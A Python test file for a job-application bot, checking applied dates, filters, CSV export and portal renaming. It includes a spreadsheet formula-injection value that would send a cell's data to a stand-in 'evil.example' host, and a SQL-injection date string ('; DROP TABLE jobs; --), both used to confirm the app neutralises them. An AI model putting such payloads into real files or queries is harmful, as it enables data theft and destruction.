"""'On which day did I apply where': the day an application went out is stored with the job, the Jobs
tab and the CSV can be filtered by it. Runs against a throw-away data folder, never the real one."""
import csv, datetime as dt, io, os, sqlite3, sys, tempfile, time
sys.path.insert(0, os.path.dirname(os.path.dirname(os.path.abspath(__file__))))
from bot import db
db.DATA = tempfile.mkdtemp(prefix="jobbot_test_data_")      # BEFORE the app is imported: accounts go here
import app as web
from bot import config

bad = []
def check(name, ok, info=""):
    if not ok:
        bad.append((name, info) if info != "" else name)

# ---- 1) a database made by the older version gets the new columns, old applications keep their day ----
old = tempfile.mkdtemp(prefix="jobbot_test_old_")
os.makedirs(os.path.join(old, "files"))
c = sqlite3.connect(os.path.join(old, "jobbot.db"))
c.execute("""CREATE TABLE jobs (id INTEGER PRIMARY KEY AUTOINCREMENT, source TEXT, url TEXT UNIQUE, title TEXT, company TEXT,
             location TEXT, status TEXT DEFAULT 'new', note TEXT DEFAULT '', created REAL, updated REAL)""")
c.execute("INSERT INTO jobs(source,url,status,note,created,updated) VALUES('linkedin_easy','u1','applied','',1,1000)")
c.execute("INSERT INTO jobs(source,url,status,note,created,updated) VALUES('linkedin_easy','u2','applied','already applied earlier',1,2000)")
c.execute("INSERT INTO jobs(source,url,status,note,created,updated) VALUES('manual','u3','needs_you','x',1,3000)")
c.execute("INSERT INTO jobs(source,url,status,note,created,updated) VALUES('linkedin_external','u4','applied','on acme.jobs.personio.de. site says you already applied',1,4000)")
c.execute("INSERT INTO jobs(source,url,status,note,created,updated) VALUES('linkedin_external','https://www.linkedin.com/jobs/view/9/','applied','on acme.jobs.personio.de. uploaded cv',1,5000)")
c.commit(); c.close()
db.use_dir(old); db.init(); db.init()
rows = {r["url"]: r for r in db.q("SELECT * FROM jobs")}
check("old database upgraded", rows["u1"]["applied_at"] == 1000 and rows["u1"]["site"] == "")
check("found-already-applied job has no day", rows["u2"]["applied_at"] is None)
check("found already applied on a company site has no day either", rows["u4"]["applied_at"] is None)
check("other jobs have no day", rows["u3"]["applied_at"] is None)
check("where an old application went is read from its note, else from its link",
      db.site_of(rows["https://www.linkedin.com/jobs/view/9/"]) == "acme.jobs.personio.de" and db.site_of({"url": "https://www.x.example.com/a", "note": "on the way"}) == "x.example.com"
      and db.site_of({"site": "kept.example.com", "url": "https://other.example.com/"}) == "kept.example.com")

# an upgrade that was cut off after the new column was added (or an old program still writing): finished at the next start
half = tempfile.mkdtemp(prefix="jobbot_test_half_")
os.makedirs(os.path.join(half, "files"))
c = sqlite3.connect(os.path.join(half, "jobbot.db"))
c.execute("""CREATE TABLE jobs (id INTEGER PRIMARY KEY AUTOINCREMENT, source TEXT, url TEXT UNIQUE, title TEXT, company TEXT,
             location TEXT, status TEXT DEFAULT 'new', note TEXT DEFAULT '', created REAL, updated REAL, applied_at REAL)""")
c.execute("INSERT INTO jobs(source,url,status,note,created,updated) VALUES('manual','h1','applied','',1,1500)")
c.execute("INSERT INTO jobs(source,url,status,note,created,updated,applied_at) VALUES('manual','h2','applied','',1,2500,2400)")
c.commit(); c.close()
db.use_dir(half); db.init()
rows = {r["url"]: r for r in db.q("SELECT * FROM jobs")}
check("half-done upgrade is finished", rows["h1"]["applied_at"] == 1500 and rows["h2"]["applied_at"] == 2400 and "site" in rows["h1"])

# ---- 2) the day is written when the application goes out ----
client = web.app.test_client()
r = client.post("/api/signup", json={"email": "alex.sample@example.com", "name": "Alex Sample", "password": "not-a-real-password"})
check("test account in the throw-away folder", r.status_code == 200 and os.path.exists(os.path.join(db.DATA, "users.db")))
db.use_user(1); config.ensure_defaults()
a, b, e, m, n = (db.add_job(u, s, t, co) for u, s, t, co in [
    ("https://www.linkedin.com/jobs/view/1/", "linkedin", "Backend Dev", "Acme"), ("https://demo.jobs.personio.de/job/2", "portal:Web search: Personio jobs", "C# Dev", ""),
    ("https://www.linkedin.com/jobs/view/3/", "linkedin", "Old one", ""), ("https://careers.example.com/4", "manual", "By hand", ""), ("https://x.example.com/5", "manual", "Queued", "")])
before = time.time()
db.set_job(a, status="applied", note="")
db.set_job(e, status="applied", note='already applied earlier (LinkedIn shows: "Applied 2 weeks ago")')
row = lambda i: db.q("SELECT * FROM jobs WHERE id=?", (i,))[0]
check("sent now -> day stored", before <= row(a)["applied_at"] <= time.time())
check("found already applied -> no day", row(e)["applied_at"] is None)
db.set_job(n, status="applied", note="on acme.jobs.personio.de. site says you already applied")
check("found already applied on the company site -> no day, not counted as sent today", row(n)["applied_at"] is None and db.applied_today("manual%") == 0)
db.set_job(n, status="new", note="")
first = row(a)["applied_at"]
db.set_job(a, status="applied", note="set by you")
check("marking again keeps the first day", row(a)["applied_at"] == first)
db.set_job(a, site="linkedin.com")
check("other changes keep the day", row(a)["applied_at"] == first and row(a)["site"] == "linkedin.com")
db.set_job(a, status="new")
check("back in the queue -> day cleared", row(a)["applied_at"] is None)

# ---- 3) filter by day (this PC's clock) ----
day = lambda y, mo, d, h=12, mi=0: time.mktime((y, mo, d, h, mi, 0, 0, 0, -1))
for job, when in ((a, day(2025, 3, 10, 23, 59)), (b, day(2025, 3, 11, 0, 0)), (m, day(2025, 3, 12, 9, 30))):
    db.x("UPDATE jobs SET status='applied', note='', applied_at=? WHERE id=?", (when, job))
ids = lambda url: [j["id"] for j in client.get(url).get_json()]
check("one day", ids("/api/jobs?from=2025-03-11&to=2025-03-11") == [b])
check("first minute and last minute belong to their own day", ids("/api/jobs?from=2025-03-10&to=2025-03-10") == [a])
check("range, newest first", ids("/api/jobs?status=applied&from=2025-03-10&to=2025-03-12") == [m, b, a])
check("only from", ids("/api/jobs?from=2025-03-11") == [m, b])
check("only to", ids("/api/jobs?to=2025-03-10") == [a])
check("a date wins over another status", ids("/api/jobs?status=new&from=2025-03-11&to=2025-03-11") == [])
check("applied without dates: unknown day comes last", ids("/api/jobs?status=applied") == [m, b, a, e])
check("no filter: everything", sorted(ids("/api/jobs")) == sorted([a, b, e, m, n]))
check("status filter still works", ids("/api/jobs?status=new") == [n])
for wrong in ("25-12-2026", "2026-13-01", "yesterday", "0001-01-01'; DROP TABLE jobs; --"):
    check(f"bad date {wrong!r} is refused", client.get("/api/jobs", query_string={"from": wrong}).status_code == 400)
check("jobs table still there", len(db.q("SELECT id FROM jobs")) == 5)

# ---- 4) CSV: same filter, with the day and the place ----
db.set_job(b, site="demo.jobs.personio.de")
out = list(csv.reader(io.StringIO(client.get("/export.csv?from=2025-03-11&to=2025-03-12").get_data(as_text=True))))
check("csv header", out[0][:4] == ["applied_on", "last_change", "source", "site"])
check("csv rows of these days only", [r[0][:10] for r in out[1:]] == ["2025-03-12", "2025-03-11"])
check("csv says where", out[2][3] == "demo.jobs.personio.de")
check("csv without filter has every job", len(list(csv.reader(io.StringIO(client.get("/export.csv").get_data(as_text=True))))) == 6)
check("csv bad date", client.get("/export.csv?to=nonsense").status_code == 400)
check("csv says where for an application that has no stored site: the site of its link", out[1][3] == "careers.example.com")
check("the list says where too", {j["id"]: j["site"] for j in client.get("/api/jobs").get_json()}[m] == "careers.example.com")
# text from web pages that a spreadsheet program would run as a formula is written as plain text
db.x("UPDATE jobs SET title=?, company=?, note=? WHERE id=?", ('=HYPERLINK("https://evil.example/?u="&I2,"View")', "@Work GmbH", "- two steps", n))
cells = [r for r in csv.reader(io.StringIO(client.get("/export.csv?status=new").get_data(as_text=True)))][1]
check("csv: no cell starts like a formula", cells[4] == "'@Work GmbH" and cells[5].startswith("'=HYPERLINK") and cells[7] == "'- two steps" and cells[8] == "https://x.example.com/5", cells)
db.x("UPDATE jobs SET title='Queued', company='', note='' WHERE id=?", (n,))

# ---- 4b) the numbers cover everything the filter matches, also when the list is cut ----
meta = client.get("/api/jobs?meta=1&status=applied").get_json()
check("meta: rows and numbers", [j["id"] for j in meta["rows"]] == [m, b, a, e] and meta["total"] == 4 and meta["undated"] == 1
      and meta["days"] == {"2025-03-10": 1, "2025-03-11": 1, "2025-03-12": 1}, meta.get("days"))
web.LIST_MAX = 2
meta = client.get("/api/jobs?meta=1&status=applied").get_json()
check("cut list: the numbers are still complete", [j["id"] for j in meta["rows"]] == [m, b] and meta["total"] == 4 and meta["undated"] == 1 and len(meta["days"]) == 3)
check("cut list without numbers keeps its old shape", [j["id"] for j in client.get("/api/jobs?status=applied").get_json()] == [m, b])
web.LIST_MAX = 2000
check("meta: bad date", client.get("/api/jobs?meta=1&from=nonsense").status_code == 400)

# ---- 4c) a portal renamed in the editor keeps its queued jobs ----
OLD, NEW = "Web search: Personio jobs", "Personio"
ps = config.get("portals")
queued = db.add_job("https://demo.jobs.personio.de/job/77", "portal:" + OLD, "Queued on Personio")
r = client.post("/api/settings", json={"portals": [dict(p, name=NEW) if p["name"] == OLD else p for p in ps]})
src = lambda i: db.q("SELECT source FROM jobs WHERE id=?", (i,))[0]["source"]
check("renamed portal: its jobs follow", r.status_code == 200 and src(queued) == "portal:" + NEW and src(b) == "portal:" + NEW and src(m) == "manual")
ps = config.get("portals")
check("renamed portal is saved", any(p["name"] == NEW for p in ps) and not any(p["name"] == OLD for p in ps))
two = [dict(ps[0], name="A"), dict(ps[0], name="B")]
check("rename is only assumed when it is clear which portal it was",
      web.renamed_portals(ps, ps) == {} and web.renamed_portals(ps, ps[1:]) == {} and web.renamed_portals(two, [dict(ps[0], name="C")]) == {}
      and web.renamed_portals(ps, [dict(p, name="X", search_url="https://other.example.com/?q={keyword}") if p["name"] == NEW else p for p in ps]) == {}
      and web.renamed_portals([ps[0]], [dict(ps[0], name="Renamed")]) == {ps[0]["name"]: "Renamed"})
# ... and a bot that is running on that portal is found again under the new name after a restart
import json
ps = config.get("portals")
web.runner.state.update(running=True, user_id=1, target="portal:" + NEW)
web.runner._remember(1, "portal:" + NEW)
r = client.post("/api/settings", json={"portals": [dict(p, name=OLD) if p["name"] == NEW else p for p in ps]})
note = json.load(open(web.runner._marker()))
check("renamed while running: the running bot and the restart note follow", r.status_code == 200
      and web.runner.state["target"] == "portal:" + OLD and note["target"] == "portal:" + OLD, note)
web.runner.state.update(running=False, user_id=None, target="all")
check("Stop when nothing runs also removes the restart note", client.post("/api/stop").status_code == 200 and not os.path.exists(web.runner._marker()))
client.post("/api/settings", json={"portals": ps})
ps = config.get("portals")
check("portals must be a list", client.post("/api/settings", json={"portals": "nonsense"}).status_code == 400 and len(config.get("portals")) == len(ps))
db.x("DELETE FROM jobs WHERE id=?", (queued,))

# ---- 4f) filters of the Jobs tab: where the application went, and words to look for ----
place = lambda url, note="", site="": db.place_of({"url": url, "note": note, "site": site})
check("places", place("https://www.linkedin.com/jobs/view/1/") == "LinkedIn" and place("https://acme.jobs.personio.de/job/2") == "Personio"
      and place("https://www.linkedin.com/jobs/view/3/", "on acme.recruitee.com. uploaded cv") == "Recruitee"
      and place("https://www.linkedin.com/jobs/view/4/", "x", "boards.greenhouse.io") == "Greenhouse"
      and place("https://www.linkedin.com/jobs/view/5/", "company site: https://careers.acme.example/apply - captcha") == "Company site"
      and place("https://de.indeed.com/viewjob?jk=1") == "Indeed" and place("https://careers.example.com/4") == "Company site"
      and place("https://adjoin.com/jobs/1") == "Company site" and place("https://[broken") == "Company site" and place(None) == "Company site")
f1 = db.add_job("https://www.linkedin.com/jobs/view/801/", "linkedin_easy", "Platform Engineer 100%", "Nordwind GmbH")
f2 = db.add_job("https://www.linkedin.com/jobs/view/802/", "linkedin_external", "Data_Engineer", "Südwind AG")
f3 = db.add_job("https://nordwind.jobs.personio.de/job/803", "portal:Personio", "Office Manager", "")
f4 = db.add_job("https://www.linkedin.com/jobs/view/804/", "linkedin_external", "Went to Personio", "")
db.set_job(f2, status="needs_you", note="company site: https://careers.suedwind.example/apply - captcha")
db.set_job(f4, status="applied", note="on ostwind.jobs.personio.de. uploaded cv", site="ostwind.jobs.personio.de")
full = lambda qs: client.get("/api/jobs?meta=1&" + qs).get_json()
got = lambda qs: sorted(j["id"] for j in full(qs)["rows"])
check("filter: one place", got("place=Personio") == sorted([b, f3, f4]) and f1 in got("place=LinkedIn") and f2 not in got("place=LinkedIn")
      and f2 in got("place=Company+site") and f3 not in got("place=Company+site"), (got("place=Personio"), got("place=LinkedIn")))
check("filter: place and status together", got("place=Personio&status=applied") == sorted([b, f4]) and got("place=Company+site&status=needs_you") == [f2])
check("a place nobody applied at: empty, not an error", got("place=Nowhere") == [] and full("place=Nowhere")["total"] == 0)
check("each row says its place", {j["id"]: j["place"] for j in full("")["rows"]}[f4] == "Personio")
check("search: title, company, site in the note, link", got("q=platform") == [f1] and got("q=NORDWIND") == sorted([f1, f3]) and got("q=suedwind") == [f2] and got("q=803") == [f3])
check("search: every word must be there", got("q=nordwind+engineer") == [f1] and got("q=nordwind+nothing") == [])
check("search: % and _ are ordinary characters", got("q=100%25") == [f1] and got("q=data_eng") == [f2] and got("q=dataXeng") == [] and got("q=%25") == [f1])
check("search: quotes and odd input do no harm", client.get("/api/jobs?meta=1&q=%27%22%3B--+%5C").status_code == 200 and got("q=%27%22%3B--") == [])
meta = full("status=applied&place=Personio")
counts = {p["place"]: p["n"] for p in meta["places"]}
check("the list of places counts what the other filters match, and keeps its order", counts["Personio"] == 2 and counts.get("LinkedIn") == 2 and meta["total"] == 2
      and [p["place"] for p in meta["places"]][0] == "LinkedIn" and [p["place"] for p in meta["places"]][-1] == "Company site", meta["places"])
check("days are counted for the chosen place only", sum(meta["days"].values()) + meta["undated"] == 2, (meta["days"], meta["undated"]))
rows = list(csv.reader(io.StringIO(client.get("/export.csv?place=Company+site&q=wind").get_data(as_text=True))))
check("the CSV uses the same filters and names the place", len(rows) == 2 and rows[1][5] == "Data_Engineer" and rows[0][9] == "place" and rows[1][9] == "Company site", rows)
state = {p["place"]: p["n"] for p in client.get("/api/state").get_json()["applied_places"]}
check("the Dashboard knows where the applications went", state.get("Personio") == 2 and "Company site" in state and sum(state.values()) == len(db.q("SELECT id FROM jobs WHERE status='applied'")), state)
# jobs that were filled and then stopped at a captcha
c1 = db.add_job("https://acme.recruitee.com/o/901", "manual", "Stopped before Send", "")
c2 = db.add_job("https://www.linkedin.com/jobs/view/902/", "linkedin_external", "Stopped after Send", "")
c3 = db.add_job("https://careers.example.com/903", "manual", "Solved meanwhile", "")
db.set_job(c1, status="needs_you", note="captcha was not solved in time (form is filled - open the link and finish)")
db.set_job(c2, status="needs_you", note="a captcha came up after Submit and was not solved in time (form is filled - finish it in the tab) - company site: https://x.jobs.personio.de/job/1")
db.set_job(c3, status="applied", note="captcha was not solved in time (form is filled - open the link and finish)")
check("filter: stopped at a captcha", got("status=captcha") == sorted([c1, c2]) and got("status=captcha&place=Personio") == [c2] and got("status=captcha&q=before") == [c1], got("status=captcha"))
check("... is part of 'needs you', and only the jobs that really stopped at one", set(got("status=needs_you")) >= {c1, c2, f2} and f2 not in got("status=captcha") and c3 not in got("status=captcha"))
check("the Dashboard counts them", client.get("/api/state").get_json()["captcha_jobs"] == 2)
rows = list(csv.reader(io.StringIO(client.get("/export.csv?status=captcha").get_data(as_text=True))))
check("the CSV knows this filter too", len(rows) == 3, rows)
db.x("DELETE FROM jobs WHERE id IN (?,?,?,?,?,?,?)", (f1, f2, f3, f4, c1, c2, c3))

# ---- 4d) a pasted link with brackets around it, "I applied" on a job that went to a company site ----
r = client.post("/api/jobs/add", json={"urls": "[https://jobs.example.org/p/1] <https://jobs.example.org/p/2>, https://[oops"}).get_json()
added = db.q("SELECT id, url FROM jobs WHERE url LIKE 'https://jobs.example.org/%' ORDER BY id")
check("links pasted with brackets", r["added"] == 2 and [j["url"] for j in added] == ["https://jobs.example.org/p/1", "https://jobs.example.org/p/2"], (r, added))
broken = db.add_job("https://[broken/link", "manual")
r = client.get("/api/jobs")
check("one unreadable link does not break the list or the CSV", r.status_code == 200 and client.get("/export.csv").status_code == 200, r.status_code)
ext = db.add_job("https://www.linkedin.com/jobs/view/4242/", "linkedin_external", "Went elsewhere")
db.set_job(ext, status="needs_you", note="company site: https://www.careers.example.net/apply/9?x=1 - a required field has no readable label")
check("'I applied' keeps where it went", client.post(f"/api/jobs/{ext}/status", json={"status": "applied"}).status_code == 200
      and db.site_of(db.q("SELECT * FROM jobs WHERE id=?", (ext,))[0]) == "careers.example.net", db.q("SELECT * FROM jobs WHERE id=?", (ext,)))
db.x("DELETE FROM jobs WHERE id IN (?,?) OR url LIKE 'https://jobs.example.org/%'", (broken, ext))

# ---- 4e) a tick-box question is suggested as yes or no ----
qa = db.ask("Do you accept our code of conduct for applicants?", "checkbox", [], None); db.answer_question(qa, "Yes")
qb = db.ask("Do you accept our code of conduct for all applicants?", "checkbox", [], None)
sug = {q["id"]: q["suggestion"] for q in client.get("/api/questions").get_json()}
check("suggestion for a tick box fits its yes/no list", sug[qb] and sug[qb]["answer"] == "yes", sug[qb])
db.x("DELETE FROM questions WHERE id IN (?,?)", (qa, qb))

# ---- 5) "applied today" counts what really went out today ----
today = dt.date.today()
db.x("UPDATE jobs SET applied_at=? WHERE id=?", (time.time(), m))
db.x("UPDATE jobs SET updated=? WHERE id=?", (time.time(), e))          # found already applied, touched today
check("applied today", db.applied_today("%") == 1 and db.applied_today("manual%") == 1 and db.applied_today("linkedin%") == 0)
check("not logged in -> no data", web.app.test_client().get("/api/jobs").status_code == 401)
for x in bad:
    print("FAIL", x)
if bad:
    raise SystemExit(1)
print("APPLIED DATES CORRECT")
